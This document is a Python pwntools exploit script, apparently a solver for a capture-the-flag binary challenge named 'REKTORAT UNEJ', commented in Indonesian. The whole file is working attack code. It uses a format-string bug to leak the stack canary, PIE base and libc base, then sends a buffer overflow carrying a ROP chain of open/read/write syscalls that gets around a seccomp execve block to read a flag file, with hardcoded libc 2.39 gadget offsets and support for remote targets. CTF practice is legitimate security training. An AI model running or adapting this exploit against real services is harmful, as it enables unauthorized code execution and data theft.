import os
_HERE = os.path.dirname(os.path.abspath(__file__))
_CHALL = os.path.dirname(_HERE)
os.chdir(_CHALL)
_BIN = os.path.join(_CHALL, 'dist', 'rektorat_unej')

#!/usr/bin/env python3
# ============================================================================
#  Solver - REKTORAT UNEJ   (PIE + Canary + Full RELRO + seccomp)
# ----------------------------------------------------------------------------
#  Alur:
#   1. Format String Bug  -> bocorin STACK CANARY (%15$p), base PIE (%17$p),
#                            base libc (%19$p)
#   2. Buffer Overflow    -> kendali return address
#   3. seccomp nge-blokir execve()  -> system("/bin/sh") GAGAL
#      jadi harus ROP jalankan syscall open/read/write (ORW) buat baca flag.
#      (rdx diset lewat gadget "mov rdx, rbx")
# ============================================================================
from pwn import *

BIN = _BIN
context.binary = elf = ELF(BIN)
context.log_level = 'info'
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

def start():
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    return process(BIN)

p = start()

# ---- STAGE 1: bocorin canary, PIE, libc lewat format string ----
p.sendlineafter(b'rektor : ', b'%15$p.%17$p.%19$p')
p.recvuntil(b'diterima: ')
canary, pie_leak, libc_leak = [int(x, 16) for x in p.recvline().strip().split(b'.')]

canary  = canary                      # %15$p  -> canary (byte akhir 0x00)
pie     = pie_leak - 0x14ef           # %17$p  -> PIE base
libc.address = libc_leak - 0x2a1ca    # %19$p  -> libc base

log.success('canary = %#x' % canary)
log.success('PIE    = %#x' % pie)
log.success('libc   = %#x' % libc.address)
assert pie & 0xfff == 0, 'PIE base tidak aligned!'
assert libc.address & 0xfff == 0, 'libc base tidak aligned!'

# ---- gadget (semua offset di libc 2.39 / Ubuntu 24.04) ----
POP_RBX      = libc.address + 0x586e4     # pop rbx ; ret
MOV_RDX_RBX  = libc.address + 0xb0233     # mov rdx, rbx ; pop rbx ; pop r12 ; pop rbp ; ret
POP_RDI      = libc.address + 0x10c08d    # pop rdi ; ret
POP_RSI      = libc.address + 0x110b7d    # pop rsi ; ret
POP_RAX      = libc.address + 0xdd337     # pop rax ; ret
SYSCALL      = libc.address + 0x99096     # syscall ; ret

def set_rdx(v):
    return [POP_RBX, v, MOV_RDX_RBX, 0, 0, 0]

def sys(nr, a0, a1, rdx):
    return set_rdx(rdx) + [POP_RAX, nr, POP_RDI, a0, POP_RSI, a1, SYSCALL]

# buffer writable di .bss binary
buf  = pie + 0x4100
buf2 = pie + 0x4300

rop  = sys(0, 0, buf, 0x20)     # read(0, buf, 0x20)   -> simpan "flag.txt"
rop += sys(2, buf, 0, 0)        # open(buf, O_RDONLY)
rop += sys(0, 3, buf2, 0x100)   # read(fd=3, buf2, 0x100)
rop += sys(1, 1, buf2, 0x100)   # write(1, buf2, 0x100)
rop += sys(60, 0, 0, 0)         # exit(0) (opsional, biar rapi)

# ---- STAGE 2: overflow (buffer 64 + canary + saved rbp) ----
payload  = b"A" * 72
payload += p64(canary)
payload += b'B' * 8
payload += b''.join(p64(x) for x in rop)

p.sendafter(b'Visi & Misi (maks 1024) : ', payload)
# data yang bakal dibaca oleh syscall read(0, buf, 0x20)
p.send(b'flag.txt\x00')

p.interactive()
